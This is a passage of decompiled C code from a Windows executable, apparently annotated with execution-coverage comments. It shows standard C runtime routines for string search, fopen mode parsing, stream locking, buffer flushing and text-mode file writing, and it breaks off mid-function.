  int v9;

  while ((a1 & 3) != 0) {
    // never ran
    v1 = *(_BYTE *)a1;
    if (v1 == a2) {
      return a1;
    }
    a1++;
    if (v1 == 0) {
      return 0;
    }
  }
  v2 = (unsigned int)a2 | (unsigned int)a2 << 8;
  v3 = v2 << 16 | v2;
  while (true) {
    // never ran
    v4 = *(_DWORD *)a1;
    v5 = v4 ^ v3;
    v6 = v4 + 0x7efefeff;
    v7 = ~v4 ^ v6;
    v8 = (int)a1 + 4;
    if (((v5 ^ v5 + 0x7efefeff) & 0x81010100U) != -0x7efeff00) {
      v9 = *(int *)a1;
      if ((unsigned __int8)v9 == a2) {
        return a1;
      }
      if ((unsigned __int8)v9 == 0) {
        break;
      }
      if ((unsigned __int8)((unsigned int)v9 >> 8) == a2) {
        return a1 + 1;
      }
      if ((unsigned __int8)((unsigned int)v9 >> 8) == 0) {
        break;
      }
      if ((unsigned __int8)((unsigned int)v9 >> 16) == a2) {
        return a1 + 2;
      }
      if ((unsigned __int8)((unsigned int)v9 >> 16) == 0) {
        break;
      }
      if ((unsigned __int8)((unsigned int)v9 >> 24) == a2) {
        return a1 + 3;
      }
      a1 = v8;
      if ((unsigned __int8)((unsigned int)v9 >> 24) == 0) {
        break;
      }
    }
    else {
      a1 = v8;
      if ((v7 & 0x81010100U) != 0 && ((v7 & 0x1010100) != 0 || (v6 & 0x80000000U) == 0)) {
        break;
      }
    }
  }
  return 0;
}


int __cdecl sub_4031f6(void)
{
  int process;

  sub_4030cd();
  process = GetCurrentProcess();
  return TerminateProcess(process,-0x3ffffbe9);
}


int __cdecl sub_40321b(int a1, int a2, int a3, int a4, int a5)
{
  int v1;

  v1 = DecodePointer(dword_519e0c);
  if (v1 == 0) {
    // never ran
    sub_4031f6();
  }
  return (int)(*(code *)v1)(a1, a2, a3, a4, a5);
}


int __cdecl sub_403248(void)
{

  return sub_40321b(0, 0, 0, 0, 0);
}


int __cdecl sub_4034fe(int a1, int a2, int a3, int a4)
{
  int v1;
  int v2;
  int v3;
  int var_C_1;
  int var_8;

  var_8 = a1;
  var_C_1 = a1;
  if (a3 != 0 && a4 != 0) {
    // never ran
    v1 = sub_408b85();
    if (v1 == -1) {
      return -1;
    }
    v2 = sub_408981(a2, a3, var_8, var_C_1);
    sub_403258(var_8);
    sub_403258(var_C_1);
    return v2;
  }
  v3 = sub_402f63();
  *(int *)v3 = 22;
  sub_403248();
  return -1;
}


int __cdecl sub_403759(int a1, unsigned int a2)
{
  unsigned int file_attributes;
  int v2;
  int v3;
  int error_code;
  int v5;
  int v6;
  int v7;

  if (a1 != 0 && (a2 & 0xfffffff9U) == 0) {
    // never ran
    file_attributes = GetFileAttributesA(a1);
    if (file_attributes != -1) {
      if ((file_attributes & 0x10) != 0 || ((file_attributes & 1) == 0 || (a2 & 2) == 0)) {
        return 0;
      }
      v2 = sub_402f76();
      *(int *)v2 = 5;
      v3 = sub_402f63();
      *(int *)v3 = 13;
    }
    else {
      error_code = GetLastError();
      sub_402f89(error_code);
    }
    v5 = sub_402f63();
    return *(int *)v5;
  }
  v6 = sub_402f76();
  *(int *)v6 = 0;
  v7 = sub_402f63();
  *(int *)v7 = 22;
  sub_403248();
  return 22;
}


int __cdecl sub_40392d(void)
{

  return sub_407cde(7);
}


int __cdecl sub_403936(void)
{

  return (int)&off_4121d0;
}


int __cdecl sub_403a0d(unsigned int a1)
{
  int v1;

  if (a1 < (unsigned int)&off_4121d0 || a1 > (unsigned int)&unk_412430) {
    // never ran
    return EnterCriticalSection(a1 + 32);
  }
  v1 = sub_407db7(((int)a1 - (int)&off_4121d0 >> 5) + 16);
  *(int *)(a1 + 12) |= 32768;
  return v1;
}


int __cdecl sub_403a4e(int a1, int a2)
{

  if (a1 > 19) {
    // never ran
    return EnterCriticalSection(a2 + 32);
  }
  sub_407db7(a1 + 16);
  *(int *)(a2 + 12) |= 32768;
  return a2;
}


int __cdecl sub_403a80(unsigned int a1)
{

  if (a1 < (unsigned int)&off_4121d0 || a1 > (unsigned int)&unk_412430) {
    // never ran
    return LeaveCriticalSection(a1 + 32);
  }
  *(int *)(a1 + 12) &= 0xffff7fffU;
  return sub_407cde(((int)a1 - (int)&off_4121d0 >> 5) + 16);
}


int __cdecl sub_403abc(int a1, int a2)
{

  if (a1 > 19) {
    // never ran
    return LeaveCriticalSection(a2 + 32);
  }
  *(int *)(a2 + 12) &= 0xffff7fffU;
  return sub_407cde(a1 + 16);
}


int __cdecl sub_404a8f(int a1, int a2, int a3, int a4)
{
  unsigned int v1;
  unsigned __int8 v2;
  unsigned __int16 v3;
  unsigned int v4;
  int v5;
  int v6;
  unsigned int v7;
  unsigned __int8 v8;
  unsigned __int8 v9;
  unsigned __int8 v10;
  unsigned __int8 v11;
  char v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int v18;
  int v19;
  int v20;
  int v21;
  int v22;
  int auStack_res8 [3];

  auStack_res8[0] = a2;
  auStack_res8[1] = a3;
  auStack_res8[2] = a4;
  v1 = dword_51a194;
  while (*(_BYTE *)a2 == ' ') {
    // never ran
    a2++;
  }
  v2 = *(_BYTE *)a2;
  if (v2 == 'a') {
    // never ran
    v3 = 265;
  }
  else {
    // never ran
    if (v2 == 'r') {
      v4 = v1 | 1;
      v3 = 0;
      goto LABEL_404af2;
    }
    if (v2 != 'w') {
      v5 = sub_402f63();
      *(int *)v5 = 22;
      sub_403248();
      return 0;
    }
    v3 = 769;
  }
  v4 = v1 | 2;
LABEL_404af2:
  v6 = a2 + 1;
  if (*(_BYTE *)v6 != 0) {
    // never ran
    v7 = v3;
    v8 = 1;
    v9 = 0;
    v10 = 0;
    v11 = 0;
    while (*(_BYTE *)v6 != 0) {
      v12 = *(char *)v6;
      if (v8 == 0) {
        break;
      }
      if (v12 > 'S') {
        if (v12 == 'T') {
          if ((v7 & 0x1000) == 0) {
            v7 |= 4096;
            goto LABEL_404c1e;
          }
        }
        else if (v12 == 'b') {
          if ((v7 & 0xc000) == 0) {
            v7 |= 32768;
            goto LABEL_404c1e;
          }
        }
        else if (v12 == 'c') {
          if (v9 == 0) {
            v4 |= 16384;
            v9 = 1;
            goto LABEL_404c1e;
          }
        }
        else if (v12 == 'n') {
          if (v9 == 0) {
            v4 &= 0xffffbfffU;
            v9 = 1;
            goto LABEL_404c1e;
          }
        }
        else {
          if (v12 != 't') {
            goto LABEL_404ccd;
          }
          if ((v7 & 0xc000) == 0) {
            v7 |= 16384;
            goto LABEL_404c1e;
          }
        }
      }
      else if (v12 == 'S') {
        if (v10 == 0) {
          v7 |= 32;
          v10 = 1;
          goto LABEL_404c1e;
        }
      }
      else {
        if (v12 == ' ') {
          goto LABEL_404c1e;
        }
        if (v12 == '+') {
          if ((v7 & 2) == 0) {
            v7 = v7 & 0xfffffffeU | 2;
            v4 = v4 & 0xfffffffcU | 0x80;
            goto LABEL_404c1e;
          }
        }
        else if (v12 == ',') {
          v11 = 1;
        }
        else if (v12 == 'D') {
          if ((v7 & 0x40) == 0) {
            v7 |= 64;
            goto LABEL_404c1e;
          }
        }
        else {
          if (v12 == 'N') {
            v7 |= 128;
            goto LABEL_404c1e;
          }
          if (v12 != 'R') {
            goto LABEL_404ccd;
          }
          if (v10 == 0) {
            v7 |= 16;
            v10 = 1;
            goto LABEL_404c1e;
          }
        }
      }
      v8 = 0;
LABEL_404c1e:
      v6++;
    }
    if (v11 != 0) {
      while (*(_BYTE *)v6 == ' ') {
        v6++;
      }
      v13 = sub_40aa37("ccs", v6, 3);
      if (v13 != 0) {
        goto LABEL_404ccd;
      }
      for (v14 = v6 + 3; *(_BYTE *)v14 == ' '; v14++) {
      }
      if (*(_BYTE *)v14 != '=') {
        goto LABEL_404ccd;
      }
      while (true) {
        v15 = v14 + 1;
        if (*(_BYTE *)v15 != ' ') {
          break;
        }
        v14 = v15;
      }
      v16 = v14 + 1;
      v17 = sub_40a8d1(v16,"UTF-8", 5);
      if (v17 != 0) {
        v18 = sub_40a8d1(v16,"UTF-16LE", 8);
        if (v18 != 0) {
          v19 = sub_40a8d1(v16,"UNICODE", 7);
          if (v19 != 0) {
            goto LABEL_404ccd;
          }
          v6 = v14 + 8;
        }
        else {
          v6 = v14 + 9;
        }
      }
      else {
        v6 = v14 + 6;
      }
    }
  }
  while (*(_BYTE *)v6 == ' ') {
    // never ran
    v6++;
  }
  if (*(_BYTE *)v6 == 0) {
    // never ran
    v20 = sub_40a6ad();
    if (v20 != 0) {
      v21 = 0;
      return v21;
    }
    dword_519e10++;
    v21 = auStack_res8[2];
    *(_DWORD *)(v21 + 12) = v4;
    *(int *)(v21 + 4) = 0;
    *(int *)v21 = 0;
    *(int *)(v21 + 8) = 0;
    *(int *)(v21 + 28) = 0;
    *(int *)(v21 + 16) = auStack_res8[0];
    return v21;
  }
LABEL_404ccd:
  v22 = sub_402f63();
  *(int *)v22 = 22;
  sub_403248();
  v21 = 0;
  return v21;
}


int __cdecl sub_404d26(void)
{
  int index;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  unsigned int v9;
  int v10;
  int v11;

  // right only while nothing it calls raises an exception: what it does then is not written
  sub_407db7(1);
  for (index = 0; dword_51b320 > index; index++) {
    // never ran
    v2 = dword_51a304 + index * 4;
    if (*(int *)v2 == 0) {
      v3 = sub_408789(56);
      *(int *)(dword_51a304 + index * 4) = v3;
      if (v3 == 0) {
        v4 = 0;
        goto LABEL_404e1f;
      }
      v5 = InitializeCriticalSectionAndSpinCount(*(int *)(dword_51a304 + index * 4) + 32, 4000);
      v6 = dword_51a304;
      if (v5 != 0) {
        v7 = index * 4;
        EnterCriticalSection(*(int *)(v6 + v7) + 32);
        v4 = *(int *)(dword_51a304 + v7);
        *(int *)(v4 + 12) = 0;
        goto LABEL_404e1f;
      }
      v8 = index * 4;
      sub_403258(*(int *)(v6 + v8));
      *(int *)(dword_51a304 + v8) = 0;
      v4 = 0;
      goto LABEL_404e1f;
    }
    v9 = *(_DWORD *)(*(int *)v2 + 12);
    if ((unsigned __int8)(v9 & 0x83) == 0 && (v9 & 0x8000) == 0) {
      if (index >= 3 && index <= 19) {
        v10 = sub_407cf5(index + 16);
        if (v10 == 0) {
          v4 = 0;
          goto LABEL_404e1f;
        }
      }
      v11 = index * 4;
      sub_403a4e(index,*(int *)(dword_51a304 + v11));
      v4 = *(int *)(dword_51a304 + v11);
      if ((unsigned __int8)(*(_BYTE *)(v4 + 12) & 0x83) == 0) {
        goto LABEL_404e1f;
      }
      sub_403abc(index, v4);
    }
  }
  v4 = 0;
LABEL_404e1f:
  if (v4 != 0) {
    // never ran
    *(int *)(v4 + 12) &= 32768;
    *(int *)(v4 + 4) = 0;
    *(int *)(v4 + 8) = 0;
    *(int *)v4 = 0;
    *(int *)(v4 + 28) = 0;
    *(int *)(v4 + 16) = -1;
  }
  sub_404e50();
  return v4;
}


int __cdecl sub_404e50(void)
{

  return sub_407cde(1);
}


__int64 __cdecl sub_404e60(int a1, int a2, int a3, unsigned int a4)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  int v6;
  __int64 v7;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = a2;
  while (true) {
    // never ran
    v2 = *(_DWORD *)(a3 + 8);
    v3 = *(_DWORD *)a2;
    v4 = *(_DWORD *)(a3 + 12);
    if (v4 == -2) {
      break;
    }
    if (a4 != -2 && a4 >= v4) {
      return CONCAT44(a4,(unsigned int)a3);
    }
    v5 = ((int)v2 ^ (int)v3) + (int)v4 * 12;
    *(int *)(a3 + 12) = *(int *)(v5 + 16);
    v1 = a4;
    if (*(int *)(v5 + 20) == 0) {
      v6 = v5 + 24;
      sub_40ab75(*(int *)v6, a1, 257);
      v7 = sub_40ab94(*(int *)v6);
      v1 = (int)((unsigned __int64)v7 >> 32);
    }
  }
  return CONCAT44((unsigned int)v1,(unsigned int)a3);
}


__int64 __fastcall sub_404f9b(int a1, int a2, int a3, int a4)
{

  return sub_404e60(a3, a4, a1, a2);
}


int __cdecl sub_404fb2(int a1, int a2)
{
  int v1;
  unsigned int v2;
  int v3;
  unsigned int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  __int64 v14;
  int v15;
  int v16;
  _BYTE auStack_res4 [8];

  *(int *)auStack_res4 = a1;
  *(int *)((int)auStack_res4 + 4) = a2;
  v1 = sub_4058e7(a2);
  *(int *)((int)auStack_res4 + 4) = v1;
  v2 = *(_DWORD *)(a2 + 12);
  if ((unsigned __int8)(v2 & 0x82) != 0) {
    // never ran
    if ((v2 & 0x40) == 0) {
      if ((v2 & 1) != 0) {
        *(int *)(a2 + 4) = 0;
        if ((v2 & 0x10) == 0) {
          *(int *)(a2 + 12) = v2 | 0x20;
          v3 = -1;
          return v3;
        }
        *(int *)a2 = *(int *)(a2 + 8);
        *(int *)(a2 + 12) = v2 & 0xfffffffeU;
      }
      v4 = *(_DWORD *)(a2 + 12);
      *(int *)(a2 + 12) = v4 & 0xffffffefU | 2;
      *(int *)(a2 + 4) = 0;
      if ((v4 & 0x10c) == 0) {
        v5 = sub_403936();
        if (a2 != v5 + 32) {
          v6 = sub_403936();
          if (a2 != v6 + 64) {
            goto LABEL_405050;
          }
        }
        v7 = sub_4091eb(*(int *)((int)auStack_res4 + 4));
        if (v7 != 0) {
          goto LABEL_405057;
        }
LABEL_405050:
        sub_40ad06(a2);
      }
LABEL_405057:
      if ((*(int *)(a2 + 12) & 0x108) == 0) {
        v8 = sub_405813(*(int *)((int)auStack_res4 + 4), auStack_res4, 1);
        v9 = 1;
      }
      else {
        v10 = *(int *)(a2 + 8);
        v11 = *(int *)a2;
        *(int *)a2 = v10 + 1;
        v9 = v11 - v10;
        *(int *)(a2 + 4) = *(int *)(a2 + 24) - 1;
        if (v9 < 1) {
          v12 = *(int *)((int)auStack_res4 + 4);
          if (v12 == -1 || v12 == -2) {
            v13 = (int)&byte_412528;
          }
          else {
            v13 = ((v12 & 0x1f) << 6) + *(int *)((v12 >> 5) * 4 + (int)&dword_51a200);
          }
          if ((unsigned __int8)(*(_BYTE *)(v13 + 4) & 0x20) != 0) {
            v14 = sub_40ac1c();
            if (((int)v14 & (int)((unsigned __int64)v14 >> 32)) == -1) {
              *(int *)(a2 + 12) |= 32;
              v3 = -1;
              return v3;
            }
          }
          v8 = 0;
        }
        else {
          v8 = sub_405813(*(int *)((int)auStack_res4 + 4), v10, v9);
        }
        *(_BYTE *)*(int *)(a2 + 8) = *(_BYTE *)auStack_res4;
      }
      if (v8 == v9) {
        v3 = (unsigned __int8)*(int *)auStack_res4;
        return v3;
      }
      *(int *)(a2 + 12) |= 32;
      v3 = -1;
      return v3;
    }
    v15 = sub_402f63();
    *(int *)v15 = 34;
  }
  else {
    // never ran
    v16 = sub_402f63();
    *(int *)v16 = 9;
  }
  *(int *)(a2 + 12) |= 32;
  return -1;
}


int __cdecl sub_405116(unsigned int a1, unsigned int a2, unsigned int a3)
{
  int v1;
  int v2;
  int v3;
  unsigned __int8 v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int code_page;
  int v13;
  unsigned __int8 v14;
  unsigned __int16 v15;
  int v16;
  int v17;
  int v18;
  char v19;
  int v20;
  int v21;
  int v22;
  int v23;
  int v24;
  int v25;
  int v26;
  int v27;
  int v28;
  int v29;
  int v30;
  int v31;
  int v32;
  unsigned __int8 v33;
  int v34;
  int v35;
  int v36;
  int v37;
  unsigned __int8 v38;
  unsigned int v39;
  int v40;
  int v41;
  unsigned __int16 v42;
  int v43;
  int length;
  int v45;
  int v46;
  int v47;
  int v48;
  int v49;
  int error_code;
  unsigned int v51;
  unsigned int v52;
  unsigned int v53;
  int v54;
  unsigned __int16 v55;
  int v56;
  int v57;
  int v58;
  int v59;
  unsigned int v60;
  unsigned int v61;
  int v62;
  unsigned int index;
  unsigned __int8 v64;
  int v65;
  int v66;
  int v67;
  int v68;
  int error_code2;
  int v70;
  int v71;
  int v72;
  int v73;
  int v74;
  int v75;
  int v76;
  int v77;
  int v78;
  _BYTE var_1B14 [6924];

  *(__int64 *)((int)var_1B14 + 0x44) = a2;
  *(int *)((int)var_1B14 + 0x40) = 0;
  if (a3 == 0) {
    // never ran
    return 0;
  }
  if (a2 != 0) {
    // never ran
    v1 = ((int)a1 >> 5) * 4 + (int)&dword_51a200;
    v2 = *(int *)v1;
    v3 = ((int)a1 & 0x1f) << 6;
    v4 = (unsigned __int8)((char)(*(char *)(v2 + v3 + 36) * 2) >> 1);
    *(int *)((int)var_1B14 + 0x34) = v1;
    *(_BYTE *)((int)var_1B14 + 0x4f) = v4;
    if ((v4 == 2 || v4 == 1) && (a3 & 1) != 0) {
      v5 = sub_402f76();
      *(int *)v5 = 0;
      v6 = sub_402f63();
      *(int *)v6 = 22;
      sub_403248();
    }
    else {
      if ((unsigned __int8)(*(_BYTE *)(v2 + v3 + 4) & 0x20) != 0) {
        *(int *)((int)var_1B14 + 0x1c) = 2;
        *(int *)((int)var_1B14 + 0x18) = 0;
        *(__int64 *)((int)var_1B14 + 0x10) = a1;
        sub_40ab97(*(int *)((int)var_1B14 + 0x10),*(int *)((int)var_1B14 + 0x14), 0, 2);
      }
      *(_DWORD *)((int)var_1B14 + 0x1c) = a1;
      v7 = sub_4091eb(a1);
      if (v7 != 0 && *(char *)(v3 + *(int *)v1 + 4) <= -1) {
        v8 = sub_4078d6();
        v9 = *(int *)(*(int *)(v8 + 108) + 20);
        *(int *)((int)var_1B14 + 0x1c) = (int)var_1B14 + 0x30;
        v10 = *(int *)(v3 + *(int *)v1);
        *(int *)((int)var_1B14 + 0x18) = v10;
        v11 = GetConsoleMode(v10,(int)var_1B14 + 0x30);
        if (v11 != 0 && (v9 != 0 || *(_BYTE *)((int)var_1B14 + 0x4f) != 0)) {
          code_page = GetConsoleCP();
          v13 = *(int *)((int)var_1B14 + 0x44);
          *(int *)((int)var_1B14 + 0x30) = code_page;
          *(int *)((int)var_1B14 + 0x3c) = 0;
          *(int *)((int)var_1B14 + 0x50) = 0;
          while (true) {
            v14 = *(_BYTE *)((int)var_1B14 + 0x4f);
            if (v14 != 0) {
              if (v14 == 1 || v14 == 2) {
                v15 = *(_WORD *)v13;
                *(int *)((int)var_1B14 + 0x50) += 2;
                *(int *)((int)var_1B14 + 0x54) = v15;
                *(int *)((int)var_1B14 + 0x2c) = (unsigned int)(v15 == 10);
                v13 += 2;
              }
              if (v14 == 1 || v14 == 2) {
                v16 = *(int *)((int)var_1B14 + 0x54);
                *(int *)((int)var_1B14 + 0x1c) = v16;
                v17 = sub_40ad4f(v16);
                if ((unsigned __int16)v17 != *(_WORD *)((int)var_1B14 + 0x54)) {
                  goto LABEL_405777;
                }
                *(int *)((int)var_1B14 + 0x48) += 2;
                if (*(int *)((int)var_1B14 + 0x2c) != 0) {
                  *(int *)((int)var_1B14 + 0x1c) = 13;
                  *(int *)((int)var_1B14 + 0x54) = 13;
                  v18 = sub_40ad4f(13);
                  if ((unsigned __int16)v18 != *(_WORD *)((int)var_1B14 + 0x54)) {
                    goto LABEL_405777;
                  }
                  (*(int *)((int)var_1B14 + 0x48))++;
                  (*(int *)((int)var_1B14 + 0x40))++;
                }
              }
            }
            else {
              v19 = *(char *)v13;
              v20 = *(int *)((int)var_1B14 + 0x34);
              *(int *)((int)var_1B14 + 0x2c) = (unsigned int)(v19 == 10);
              v21 = *(int *)v20 + v3;
              if (*(int *)(v21 + 56) == 0) {
                *(int *)((int)var_1B14 + 0x1c) = v19;
                v22 = sub_409e08((int)v19);
                if (v22 != 0) {
                  v23 = *(int *)((int)var_1B14 + 0x44) - v13 + (int)a3;
                  if (v23 == 0 || v23 == 1) {
                    break;
                  }
                  *(int *)((int)var_1B14 + 0x1c) = 2;
                  *(int *)((int)var_1B14 + 0x18) = v13;
                  *(int *)((int)var_1B14 + 0x14) = (int)var_1B14 + 0x54;
                  v24 = sub_40aea7((int)var_1B14 + 0x54, v13, 2);
                  if (v24 == -1) {
                    goto LABEL_405783;
                  }
                  (*(int *)((int)var_1B14 + 0x50))++;
                  v13++;
                  goto LABEL_405315;
                }
                *(int *)((int)var_1B14 + 0x1c) = 1;
                *(int *)((int)var_1B14 + 0x18) = v13;
              }
              else {
                *(_BYTE *)((int)var_1B14 + 0x1b04) = *(_BYTE *)(v21 + 52);
                *(char *)((int)var_1B14 + 0x1b05) = v19;
                *(int *)(v21 + 56) = 0;
                *(int *)((int)var_1B14 + 0x1c) = 2;
                *(int *)((int)var_1B14 + 0x18) = (int)var_1B14 + 0x1b04;
              }
              *(int *)((int)var_1B14 + 0x14) = (int)var_1B14 + 0x54;
              v25 = sub_40aea7((int)var_1B14 + 0x54,*(int *)((int)var_1B14 + 0x18),*(int *)((int)var_1B14 + 0x1c));
              if (v25 == -1) {
                goto LABEL_405783;
              }
LABEL_405315:
              *(int *)((int)var_1B14 + 0x1c) = 0;
              *(int *)((int)var_1B14 + 0x18) = 0;
              *(int *)((int)var_1B14 + 0x14) = 5;
              *(int *)((int)var_1B14 + 0x10) = (int)var_1B14 + 0x1b04;
              *(int *)((int)var_1B14 + 0xc) = 1;
              *(int *)((int)var_1B14 + 8) = (int)var_1B14 + 0x54;
              *(__int64 *)var_1B14 = *(_DWORD *)((int)var_1B14 + 0x30);
              v13++;
              (*(int *)((int)var_1B14 + 0x50))++;
              v26 = WideCharToMultiByte(*(int *)var_1B14,*(int *)((int)var_1B14 + 4),(int)var_1B14 + 0x54, 1,(int)var_1B14 + 0x1b04, 5, 0, 0);
              if (v26 == 0) {
                goto LABEL_405783;
              }
              *(__int64 *)((int)var_1B14 + 0x18) = (unsigned __int64)((unsigned int)var_1B14 + 0x3c);
              *(int *)((int)var_1B14 + 0x14) = v26;
              *(int *)((int)var_1B14 + 0x10) = (int)var_1B14 + 0x1b04;
              v27 = *(int *)(v3 + *(int *)*(int *)((int)var_1B14 + 0x34));
              *(int *)((int)var_1B14 + 0xc) = v27;
              v28 = WriteFile(v27,(int)var_1B14 + 0x1b04, v26,*(int *)((int)var_1B14 + 0x18),*(int *)((int)var_1B14 + 0x1c));
              if (v28 == 0) {
                goto LABEL_405777;
              }
              *(int *)((int)var_1B14 + 0x48) = *(int *)((int)var_1B14 + 0x50) + *(int *)((int)var_1B14 + 0x40);
              if (*(int *)((int)var_1B14 + 0x3c) < v26) {
                goto LABEL_405783;
              }
              if (*(int *)((int)var_1B14 + 0x2c) != 0) {
                *(__int64 *)((int)var_1B14 + 0x18) = (unsigned __int64)((unsigned int)var_1B14 + 0x3c);
                *(int *)((int)var_1B14 + 0x14) = 1;
                *(int *)((int)var_1B14 + 0x10) = (int)var_1B14 + 0x1b04;
                v29 = *(int *)*(int *)((int)var_1B14 + 0x34);
                *(_BYTE *)((int)var_1B14 + 0x1b04) = 13;
                v30 = *(int *)(v3 + v29);
                *(int *)((int)var_1B14 + 0xc) = v30;
                v31 = WriteFile(v30,(int)var_1B14 + 0x1b04, 1,*(int *)((int)var_1B14 + 0x18),*(int *)((int)var_1B14 + 0x1c));
                if (v31 == 0) {
                  goto LABEL_405777;
                }
                if (*(int *)((int)var_1B14 + 0x3c) < 1) {
                  goto LABEL_405783;
                }
                (*(int *)((int)var_1B14 + 0x40))++;
                (*(int *)((int)var_1B14 + 0x48))++;
              }
            }
            if (*(_DWORD *)((int)var_1B14 + 0x50) >= a3) {
              goto LABEL_405783;
            }
          }
          v32 = *(int *)v20;
          v33 = *(_BYTE *)v13;
          (*(int *)((int)var_1B14 + 0x48))++;
          *(_BYTE *)(v3 + v32 + 52) = v33;
          *(int *)(v3 + *(int *)v20 + 56) = 1;
          goto LABEL_405783;
        }
      }
      v34 = *(int *)v1;
      if (*(char *)(v34 + v3 + 4) > -1) {
        *(__int64 *)((int)var_1B14 + 0x18) = (unsigned __int64)((unsigned int)var_1B14 + 0x38);
        *(_DWORD *)((int)var_1B14 + 0x14) = a3;
        v35 = *(int *)((int)var_1B14 + 0x44);
        *(int *)((int)var_1B14 + 0x10) = v35;
        v36 = *(int *)(v34 + v3);
        *(int *)((int)var_1B14 + 0xc) = v36;
        v37 = WriteFile(v36, v35, a3,*(int *)((int)var_1B14 + 0x18),*(int *)((int)var_1B14 + 0x1c));
        if (v37 != 0) {
          *(int *)((int)var_1B14 + 0x54) = 0;
          *(int *)((int)var_1B14 + 0x48) = *(int *)((int)var_1B14 + 0x38);
          goto LABEL_405783;
        }
      }
      else {
        v38 = *(_BYTE *)((int)var_1B14 + 0x4f);
        *(int *)((int)var_1B14 + 0x54) = 0;
        if (v38 != 0) {
          if (v38 != 2) {
            *(int *)((int)var_1B14 + 0x3c) = *(int *)((int)var_1B14 + 0x44);
            while (true) {
              *(int *)((int)var_1B14 + 0x50) = 0;
              *(int *)((int)var_1B14 + 0x1c) = 2;
              v39 = *(int *)((int)var_1B14 + 0x3c) - *(int *)((int)var_1B14 + 0x44);
              v40 = (int)var_1B14 + 0x1458;
              while (a3 > v39) {
                v41 = *(int *)((int)var_1B14 + 0x3c);
                v42 = *(_WORD *)v41;
                *(int *)((int)var_1B14 + 0x3c) = v41 + 2;
                if (v42 == 10) {
                  *(int *)((int)var_1B14 + 0x1c) = 13;
                  *(_WORD *)v40 = 13;
                  *(int *)((int)var_1B14 + 0x50) += 2;
                  v40 += 2;
                }
                *(int *)((int)var_1B14 + 0x50) += 2;
                *(_WORD *)v40 = v42;
                v40 += 2;
                v39 += 2;
                if (*(_DWORD *)((int)var_1B14 + 0x50) >= 1704) {
                  goto LABEL_4056a9;
                }
              }
LABEL_4056a9:
              *(int *)((int)var_1B14 + 0x1c) = 0;
              *(int *)((int)var_1B14 + 0x18) = 0;
              *(int *)((int)var_1B14 + 0x14) = 3413;
              *(int *)((int)var_1B14 + 0x10) = (int)var_1B14 + 0x700;
              v43 = (v40 - ((int)var_1B14 + 0x1458)) / 2;
              *(int *)((int)var_1B14 + 0xc) = v43;
              *(int *)((int)var_1B14 + 8) = (int)var_1B14 + 0x1458;
              *(int *)((int)var_1B14 + 4) = 0;
              *(int *)var_1B14 = 65001;
              length = WideCharToMultiByte(65001, 0,(int)var_1B14 + 0x1458, v43,(int)var_1B14 + 0x700, 3413, 0, 0);
              if (length == 0) {
                break;
              }
              v45 = 0;
              while (true) {
                *(__int64 *)((int)var_1B14 + 0x18) = (unsigned __int64)((unsigned int)var_1B14 + 0x38);
                v46 = length - v45;
                *(int *)((int)var_1B14 + 0x14) = v46;
                v47 = (int)var_1B14 + v45 + 1792;
                *(int *)((int)var_1B14 + 0x10) = v47;
                v48 = *(int *)(v3 + *(int *)*(int *)((int)var_1B14 + 0x34));
                *(int *)((int)var_1B14 + 0xc) = v48;
                v49 = WriteFile(v48, v47, v46,*(int *)((int)var_1B14 + 0x18),*(int *)((int)var_1B14 + 0x1c));
                if (v49 == 0) {
                  break;
                }
                v45 += *(int *)((int)var_1B14 + 0x38);
                if (v45 >= length) {
                  goto LABEL_405723;
                }
              }
              error_code = GetLastError();
              *(int *)((int)var_1B14 + 0x54) = error_code;
LABEL_405723:
              if (v45 < length) {
                goto LABEL_405783;
              }
              v51 = *(_DWORD *)((int)var_1B14 + 0x3c) - *(_DWORD *)((int)var_1B14 + 0x44);
              *(_DWORD *)((int)var_1B14 + 0x48) = v51;
              if (v51 >= a3) {
                goto LABEL_405783;
              }
            }
          }
          else {
            v52 = *(int *)((int)var_1B14 + 0x44);
            while (true) {
              *(int *)((int)var_1B14 + 0x50) = 0;
              *(int *)((int)var_1B14 + 0x1c) = 2;
              v53 = v52 - *(int *)((int)var_1B14 + 0x44);
              v54 = (int)var_1B14 + 0x58;
              while (a3 > v53) {
                v55 = *(_WORD *)v52;
                v52 += 2;
                *(_DWORD *)((int)var_1B14 + 0x30) = v52;
                if (v55 == 10) {
                  *(int *)((int)var_1B14 + 0x40) += 2;
                  *(int *)((int)var_1B14 + 0x1c) = 13;
                  *(_WORD *)v54 = 13;
                  *(int *)((int)var_1B14 + 0x50) += 2;
                  v54 += 2;
                  v52 = *(int *)((int)var_1B14 + 0x30);
                }
                *(int *)((int)var_1B14 + 0x50) += 2;
                *(_WORD *)v54 = v55;
                v54 += 2;
                v53 += 2;
                if (*(_DWORD *)((int)var_1B14 + 0x50) >= 5118) {
                  goto LABEL_4055da;
                }
              }
LABEL_4055da:
              v56 = v54 - ((int)var_1B14 + 0x58);
              *(__int64 *)((int)var_1B14 + 0x18) = (unsigned __int64)((unsigned int)var_1B14 + 0x38);
              *(int *)((int)var_1B14 + 0x14) = v56;
              *(int *)((int)var_1B14 + 0x10) = (int)var_1B14 + 0x58;
              v57 = *(int *)(v3 + *(int *)*(int *)((int)var_1B14 + 0x34));
              *(int *)((int)var_1B14 + 0xc) = v57;
              v58 = WriteFile(v57,(int)var_1B14 + 0x58, v56,*(int *)((int)var_1B14 + 0x18),*(int *)((int)var_1B14 + 0x1c));
              if (v58 == 0) {
                break;
              }
              v59 = *(int *)((int)var_1B14 + 0x38);
              *(int *)((int)var_1B14 + 0x48) += v59;
              if (v59 < v56) {
                goto LABEL_405783;
              }
              if (v52 - *(_DWORD *)((int)var_1B14 + 0x44) >= a3) {
                goto LABEL_405783;
              }
            }
          }
        }
        else {
          v60 = *(int *)((int)var_1B14 + 0x44);
          while (true) {
            v61 = v60 - *(int *)((int)var_1B14 + 0x44);
            v62 = (int)var_1B14 + 0x58;
            for (index = 0; index < 0x13ff && v61 < a3; index++) {
              v64 = *(_BYTE *)v60;
              v60++;
              *(_DWORD *)((int)var_1B14 + 0x30) = v60;
              if (v64 == 10) {
                (*(int *)((int)var_1B14 + 0x40))++;
                *(_BYTE *)v62 = 13;
                v62++;
                index++;
              }
              *(_BYTE *)v62 = v64;
              v61++;
